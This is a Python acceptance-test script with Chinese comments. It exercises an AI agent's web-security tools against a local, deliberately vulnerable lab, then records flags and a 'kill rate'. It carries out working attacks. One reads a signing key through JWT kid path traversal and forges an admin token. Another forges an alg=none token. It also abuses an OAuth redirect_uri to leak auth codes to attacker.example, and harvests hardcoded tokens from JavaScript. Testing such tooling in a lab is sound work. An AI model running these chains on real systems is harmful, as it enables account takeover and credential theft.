"""P12-A 感知工具的 L1 变体靶场验收（在 aias-ai 容器内执行）。

为什么在容器内：工具 handler 是 ai 服务进程内的 Python 函数，直接 import 才是
"真工具真打靶场"；从宿主机照搬一份实现就是自欺。

覆盖（docs/acceptance/matrix.json P12A-01..05）：
  P12A-01  5 个工具都注册、schema 完整（registry 侧另有一条单测）
  P12A-02  GraphQL introspection（variant a 开 / b 关但 __type 可用）
  P12A-03  JWT：a 靠 kid 目录遍历读密钥后重签；b 靠 alg=none
  P12A-04  OAuth redirect_uri 绕过（a 前缀 / b 全开放）
  P12A-05  JS 隐藏 API + 硬编码 token，并记录首杀率

用法：
    docker exec aias-ai python /app/scripts/e2e/verify_p12a_lab.py
    docker exec aias-ai python /app/scripts/e2e/verify_p12a_lab.py --only P12A-03
退出码 0 = 全 PASS。
"""
from __future__ import annotations

import argparse
import asyncio
import json
import os
import sys
import urllib.parse
from datetime import datetime, timezone
from typing import Any

import httpx

from app.agent.authz_tools import AUTHZ_HANDLERS, AUTHZ_TOOL_SCHEMAS

LAB = os.getenv("LAB_URL", "http://lab-l1:18100").rstrip("/")
RESULTS: list[dict[str, Any]] = []
KILLS: list[dict[str, Any]] = []


def check(item: str, name: str, ok: bool, detail: Any = None) -> bool:
    RESULTS.append({"item": item, "check": name, "ok": bool(ok), "detail": detail})
    print(f"[{'PASS' if ok else 'FAIL'}] {item} {name}" + ("" if detail is None else f" -> {detail}"))
    return ok


def client() -> httpx.Client:
    return httpx.Client(base_url=LAB, timeout=20, trust_env=False, follow_redirects=False)


async def call(tool: str, args: dict) -> dict:
    handler = AUTHZ_HANDLERS[tool]
    try:
        return await handler(args, 0, "p12a-acceptance")
    except Exception as exc:  # noqa: BLE001 工具异常要在验收里显式暴露
        return {"error": f"{type(exc).__name__}: {exc}"}


# ------------------------------------------------------------------ GraphQL
async def graphql_checks(http: httpx.Client) -> None:
    on = await call("graphql_schema_dump", {"url": f"{LAB}/graphql?variant=a"})
    has_flag_field = "flag_graphql" in json.dumps(on, ensure_ascii=False)
    check("P12A-02", "variant=a introspection 开启", bool(on.get("introspection_enabled")),
          {"types": on.get("types_count"), "queries": len(on.get("queries") or [])})
    check("P12A-02", "variant=a 发现隐藏字段 flag_graphql", has_flag_field,
          {"reason": str(on.get("reason"))[:120]})
    if on.get("introspection_enabled") and has_flag_field:
        KILLS.append({"target": "graphql", "variant": "a", "tool": "graphql_schema_dump"})

    off = await call("graphql_schema_dump", {"url": f"{LAB}/graphql?variant=b"})
    check("P12A-02", "variant=b introspection 关闭", off.get("introspection_enabled") is False,
          {"reason": str(off.get("reason"))[:120]})
    check("P12A-02", "variant=b 仍能通过 __type 半盲探测",
          bool(off.get("queries") or off.get("types_count")),
          {"types": off.get("types_count")})

    # 直接确认 flag 真实存在（靶场侧）
    flag = http.get("/flag/graphql").json().get("flag", "")
    check("P12A-02", "靶场 flag 可取（对照）", flag.startswith("flag{graphql"), flag[:24])


# ---------------------------------------------------------------------- JWT
async def jwt_checks(http: httpx.Client) -> None:
    login_a = http.post("/jwt/login", params={"variant": "a"}).json()
    token_a = login_a.get("token", "")
    inspected = await call("jwt_inspect", {"token": token_a})
    kid = ((inspected.get("header") or {}).get("kid") or "")
    check("P12A-03", "variant=a 识别 kid 目录遍历",
          bool(inspected.get("kid_traversal")) and ".." in kid, {"kid": kid})

    # 按工具给出的线索读密钥文件（这一步是"利用"，不是工具本身）。
    # 注意：kid 里的 ../ 必须百分号编码，否则 HTTP 客户端会先做路径归一化（raw 会 404）。
    encoded_kid = kid.replace("/", "%2F")
    secret = http.get(f"/jwks/{encoded_kid}", params={"variant": "a"}).text.strip()
    forged_a = await call("jwt_forge", {
        "token": token_a, "alg": "HS256", "secret": secret,
        "claims": {"role": "admin", "sub": "admin"},
    })
    admin_a = http.get("/jwt/admin", params={"variant": "a"},
                       headers={"Authorization": f"Bearer {forged_a.get('token', '')}"})
    flag_a = ""
    if admin_a.status_code == 200:
        flag_a = admin_a.json().get("flag", "")
    check("P12A-03", "variant=a kid 遍历 → 重签 → /jwt/admin 通过",
          flag_a.startswith("flag{jwt"),
          {"status": admin_a.status_code, "secret_len": len(secret), "via": admin_a.text[:100]})
    if flag_a:
        KILLS.append({"target": "jwt", "variant": "a", "tool": "jwt_inspect+jwt_forge"})

    login_b = http.post("/jwt/login", params={"variant": "b"}).json()
    token_b = login_b.get("token", "")
    forged_b = await call("jwt_forge", {
        "token": token_b, "alg": "none", "claims": {"role": "admin", "sub": "admin"},
    })
    admin_b = http.get("/jwt/admin", params={"variant": "b"},
                       headers={"Authorization": f"Bearer {forged_b.get('token', '')}"})
    flag_b = ""
    if admin_b.status_code == 200:
        flag_b = admin_b.json().get("flag", "")
    check("P12A-03", "variant=b alg=none 伪造 → /jwt/admin 通过",
          flag_b.startswith("flag{jwt"), {"status": admin_b.status_code, "via": admin_b.text[:100]})
    if flag_b:
        KILLS.append({"target": "jwt", "variant": "b", "tool": "jwt_forge"})

    none_judge = await call("jwt_inspect", {"token": "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoiYWRtaW4ifQ."})
    check("P12A-03", "jwt_inspect 对 alg=none 有自己的判定",
          bool(none_judge.get("alg_none")), none_judge.get("alg_none"))


# -------------------------------------------------------------------- OAuth
async def oauth_checks(http: httpx.Client) -> None:
    url_a = (f"{LAB}/oauth/authorize?variant=a&client_id=lab"
             "&redirect_uri=https://lab.trusted.example/callback&state=s1")
    mapped_a = await call("oauth_flow_map", {"authorize_url": url_a})
    verdict_a = str(mapped_a.get("verdict") or "")
    check("P12A-04", "variant=a 判定 redirect_uri 可绕过",
          verdict_a in ("prefix_bypass", "open", "wildcard"), {"verdict": verdict_a})

    probe_a = http.get("/oauth/authorize", params={
        "variant": "a", "client_id": "lab", "state": "s1",
        "redirect_uri": "https://lab.evil.test/callback",
    })
    code_a = ""
    if probe_a.status_code in (301, 302, 303, 307):
        location = probe_a.headers.get("location", "")
        if "code=" in location:
            code_a = urllib.parse.unquote(location.split("code=", 1)[1].split("&")[0])
    check("P12A-04", "variant=a 实际 302 到 Evil 域并带 code",
          code_a.startswith("flag{oauth"), {"status": probe_a.status_code, "code": code_a[:24]})
    if code_a:
        KILLS.append({"target": "oauth", "variant": "a", "tool": "oauth_flow_map"})

    url_b = f"{LAB}/oauth/authorize?variant=b&client_id=lab&redirect_uri=https://attacker.example/cb"
    mapped_b = await call("oauth_flow_map", {"authorize_url": url_b})
    verdict_b = str(mapped_b.get("verdict") or "")
    check("P12A-04", "variant=b 判定 redirect 完全开放",
          verdict_b in ("open", "wildcard"), {"verdict": verdict_b})

    probe_b = http.get("/oauth/authorize", params={
        "variant": "b", "client_id": "lab", "redirect_uri": "https://attacker.example/cb",
    })
    check("P12A-04", "variant=b 302 到任意域", probe_b.status_code in (301, 302, 303, 307),
          {"status": probe_b.status_code, "location": probe_b.headers.get("location", "")[:60]})


# ----------------------------------------------------------------- JS / API
async def js_checks(http: httpx.Client) -> None:
    out = await call("js_api_extract", {"url": f"{LAB}/app.js"})
    endpoints = [str(e) for e in (out.get("endpoints") or [])]
    # secrets 是结构化条目：{"rule","match","preview","offset"}；兼容纯字符串返回
    raw_secrets = out.get("secrets") or []
    secrets = [str(item.get("match") if isinstance(item, dict) else item) for item in raw_secrets]
    hidden = [str(p) for p in (out.get("hidden_paths") or [])]
    blob = " ".join(endpoints + hidden + secrets)
    check("P12A-05", "从 JS 提取到隐藏 API 路径",
          "/api/v1/internal/debug" in blob or "internal/debug" in blob,
          {"endpoints": endpoints[:6], "hidden": hidden[:6]})
    check("P12A-05", "从 JS 提取到硬编码 token 候选",
          any(s.startswith("sk-lab-") for s in secrets), {"secrets": secrets[:4]})

    token = ""
    for candidate in [s for s in secrets if s.startswith("sk-lab-")]:
        resp = http.get("/api/v1/internal/debug", headers={"X-Lab-Token": candidate})
        if resp.status_code == 200:
            token = candidate
            flag = resp.json().get("flag", "")
            check("P12A-05", "用提取到的 token 取到隐藏 API flag", flag.startswith("flag{js"),
                  {"token": candidate[:16], "flag": flag[:24]})
            if flag:
                KILLS.append({"target": "js", "variant": "a", "tool": "js_api_extract"})
            break
    else:
        check("P12A-05", "用提取到的 token 取到隐藏 API flag", False, "all candidates rejected")


async def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--only", default="all",
                        choices=["all", "P12A-01", "P12A-02", "P12A-03", "P12A-04", "P12A-05"])
    args = parser.parse_args()
    only = args.only.upper() if args.only != "all" else "ALL"

    if only in ("ALL", "P12A-01"):
        names = [s["function"]["name"] for s in AUTHZ_TOOL_SCHEMAS]
        expected = ["graphql_schema_dump", "jwt_inspect", "jwt_forge", "oauth_flow_map",
                    "js_api_extract"]
        check("P12A-01", "5 个工具 schema 齐全且 handler 对齐",
              names == expected and set(AUTHZ_HANDLERS) == set(expected), names)

    http = client()
    try:
        if only in ("ALL", "P12A-02"):
            await graphql_checks(http)
        if only in ("ALL", "P12A-03"):
            await jwt_checks(http)
        if only in ("ALL", "P12A-04"):
            await oauth_checks(http)
        if only in ("ALL", "P12A-05"):
            await js_checks(http)
    finally:
        http.close()

    total_targets = 4
    summary = {
        "stage": "P12A",
        "only": args.only,
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "lab": LAB,
        "results": RESULTS,
        "kills": KILLS,
        "kill_rate": f"{len({k['target'] for k in KILLS})}/{total_targets}",
        "pass": sum(1 for r in RESULTS if r["ok"]),
        "fail": sum(1 for r in RESULTS if not r["ok"]),
    }
    try:
        path = os.path.join(os.getenv("P12A_EVIDENCE_DIR", "/tmp"),
                            f"p12a-lab-{args.only}.json")
        with open(path, "w", encoding="utf-8") as handle:
            json.dump(summary, handle, ensure_ascii=False, indent=2)
        print(f"evidence: {path}")
    except Exception as exc:  # noqa: BLE001
        print(f"[WARN] evidence write failed: {exc}")
    print(f"summary: PASS={summary['pass']} FAIL={summary['fail']} kill_rate={summary['kill_rate']}")
    return 0 if summary["fail"] == 0 else 1


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
